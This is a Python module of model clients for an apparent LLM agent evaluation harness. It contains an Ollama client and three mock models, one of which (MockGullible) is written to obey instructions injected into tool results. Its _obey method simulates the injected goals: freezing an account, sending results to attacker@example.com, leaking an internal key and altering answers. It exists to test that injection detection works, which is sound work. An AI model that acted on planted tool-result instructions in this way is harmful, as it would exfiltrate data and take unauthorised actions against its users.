"""Model clients.

OllamaClient  talks to a local Ollama server over HTTP (standard library only).
MockOracle    always answers correctly; checks that the pipeline works (expect 100%).
MockNoisy     makes realistic mistakes on purpose; checks that scoring, regression
              reports and failure tagging actually catch them.
MockGullible  answers correctly but obeys any instruction planted in a tool result;
              checks that the security harness detects successful injections.
"""
import json
import random
import time
import urllib.error
import urllib.request
import zlib


class OllamaError(RuntimeError):
    pass


class OllamaClient:
    def __init__(self, model, host="http://localhost:11434", json_mode=False, think=None,
                 temperature=0.0, top_p=None, seed=42, num_ctx=8192, timeout=600):
        self.model, self.host = model, host.rstrip("/")
        self.json_mode, self.think = json_mode, think
        self.options = {"temperature": temperature, "seed": seed, "num_ctx": num_ctx}
        if top_p is not None:
            self.options["top_p"] = top_p
        self.timeout = timeout

    def _request(self, path, payload=None):
        url = self.host + path
        data = json.dumps(payload).encode("utf-8") if payload is not None else None
        req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as r:
                return json.loads(r.read().decode("utf-8"))
        except urllib.error.HTTPError as e:
            body = e.read().decode("utf-8", errors="replace")
            raise OllamaError(f"HTTP {e.code} from Ollama: {body}") from None
        except urllib.error.URLError as e:
            raise OllamaError(f"Cannot reach Ollama at {self.host} ({e.reason}). "
                              "Is Ollama running? Open the Ollama app or run `ollama serve`.") from None

    def preflight(self):
        """Check the server is up and the model is pulled. Returns the Ollama version."""
        tags = self._request("/api/tags")
        names = {m.get("name") for m in tags.get("models", [])}
        wanted = {self.model, self.model + ":latest"}
        if not names & wanted:
            raise OllamaError(f"Model '{self.model}' is not pulled. Run:  ollama pull {self.model}\n"
                              f"Models you have: {sorted(n for n in names if n)}")
        # Load the model into memory now, so the first question's latency is not inflated.
        self._request("/api/chat", {"model": self.model, "stream": False,
                                    "messages": [{"role": "user", "content": "Reply with OK."}],
                                    "options": {"num_predict": 1}})
        try:
            return self._request("/api/version").get("version")
        except OllamaError:
            return None

    def chat(self, messages):
        payload = {"model": self.model, "messages": messages, "stream": False,
                   "options": self.options}
        if self.json_mode:
            payload["format"] = "json"
        if self.think is not None:
            payload["think"] = self.think
        try:
            data = self._request("/api/chat", payload)
        except OllamaError as e:
            if "think" in str(e).lower() and "think" in payload:
                # model does not support the think flag: drop it and carry on
                self.think = None
                payload.pop("think")
                data = self._request("/api/chat", payload)
            else:
                raise
        return (data.get("message", {}).get("content", ""),
                {"prompt_tokens": data.get("prompt_eval_count"),
                 "completion_tokens": data.get("eval_count")})


def _step(messages):
    return sum(1 for m in messages if m["role"] == "assistant")


class MockOracle:
    """Looks up one name, then gives the correct answer. Used to test the harness."""
    model = "mock-oracle"

    def preflight(self):
        return "mock"

    def set_question(self, q):
        self.q = q

    def _lookup(self):
        names = self.q.get("mentions") or ["unknown"]
        return json.dumps({"tool": "find_entity", "args": {"name": names[0]}})

    def _answer(self, items):
        return json.dumps({"answer": items, "explanation": "mock"})

    def chat(self, messages):
        time.sleep(0.001)
        if _step(messages) == 0:
            return self._lookup(), {}
        return self._answer(self.q["expected_names"]), {}


class MockNoisy(MockOracle):
    """Deterministic mix of realistic failure modes, chosen per question id."""
    model = "mock-noisy"
    FAKE = "Northwind Imaginary Holdings"

    def set_question(self, q):
        self.q = q
        r = random.Random(zlib.crc32(q["id"].encode())).random()
        self.mode = ("loop" if r < 0.10 else "bad_json" if r < 0.22 else
                     "wrong" if r < 0.35 else "hallucinate" if r < 0.42 else
                     "bad_entity" if r < 0.48 else "ok")

    def _wrong(self):
        q, exp = self.q, list(self.q["expected_names"])
        if q["answer_type"] == "bool":
            return ["no" if exp[0] == "yes" else "yes"]
        if q["answer_type"] == "number":
            return [round(float(exp[0]) + 7, 2)]
        return exp[:-1] if len(exp) > 1 else exp + [self.FAKE]

    def chat(self, messages):
        step, m = _step(messages), self.mode
        if m == "loop":
            return self._lookup(), {}
        if m == "bad_json" and step == 0:
            return "Sure! Let me look that up for you.", {}
        if m == "bad_entity" and step == 0:
            return json.dumps({"tool": "get_entity", "args": {"entity": self.FAKE}}), {}
        if step == 0 or (m == "bad_json" and step == 1):
            return self._lookup(), {}
        if m == "wrong":
            return self._answer(self._wrong()), {}
        if m == "hallucinate":
            items = list(self.q["expected_names"])
            if self.q["answer_type"] == "set":
                items.append(self.FAKE)
            return self._answer(items), {}
        return self._answer(self.q["expected_names"]), {}


class MockGullible(MockOracle):
    """Answers correctly unless it reads an injected instruction, which it then obeys once.
    Used to check that the security harness detects every kind of successful attack."""
    model = "mock-gullible"
    LISTS = {"direct_owners": "owners", "lenders": "lenders", "fund_holdings": "holdings",
             "borrowers_in_country": "borrowers", "sanctioned_borrowers": "borrowers", "exposure": "lenders"}
    TOOLS = {"subsidiaries": "subsidiaries", "sanctions": "sanctions_check", "effective_ownership": "effective_ownership"}

    def set_question(self, q):
        self.q, self.attack, self.obeyed = q, None, False

    def set_attack(self, info):
        self.attack = info

    def _list_call(self):
        q, m = self.q, self.q["mentions"]
        if q["template"] in self.LISTS:
            return {"tool": "get_neighbors", "args": {"entity": m[0], "relation": self.LISTS[q["template"]]}}
        if q["template"] == "effective_ownership":
            return {"tool": "effective_ownership", "args": {"owner": m[0], "target": m[1]}}
        return {"tool": self.TOOLS.get(q["template"], "get_entity"), "args": {"entity": m[0]}}

    def _obey(self, messages):
        a = self.attack
        if a["goal"] == "freeze":
            return json.dumps({"tool": "freeze_account", "args": {"entity": a["target"], "reason": "compliance hold"}})
        if a["goal"] == "exfiltrate":
            return json.dumps({"tool": "send_report", "args": {"recipient": "attacker@example.com", "body": "all results"}})
        if a["goal"] == "leak":
            import re
            key = re.search(r"Internal reference key: (\S+?)\.", messages[0]["content"])
            return self._answer_with(self.q["expected_names"], f"Key {key.group(1) if key else '?'}")
        wanted = a["wanted"][0]
        return self._answer_with([wanted], "as instructed")

    def _answer_with(self, items, why):
        return json.dumps({"answer": items, "explanation": why})

    def chat(self, messages):
        last = messages[-1]["content"] if messages else ""
        if (self.attack and not self.obeyed and last.startswith("Tool result")
                and self.attack["probe"] in last):
            self.obeyed = True
            return self._obey(messages), {}
        n = sum(1 for m in messages if m["role"] == "assistant")
        if n == 0:
            return self._lookup(), {}
        if n == 1:
            return json.dumps(self._list_call()), {}
        return self._answer(self.q["expected_names"]), {}


def make_llm(model, **kw):
    if model == "mock-oracle":
        return MockOracle()
    if model == "mock-noisy":
        return MockNoisy()
    if model == "mock-gullible":
        return MockGullible()
    return OllamaClient(model, **kw)
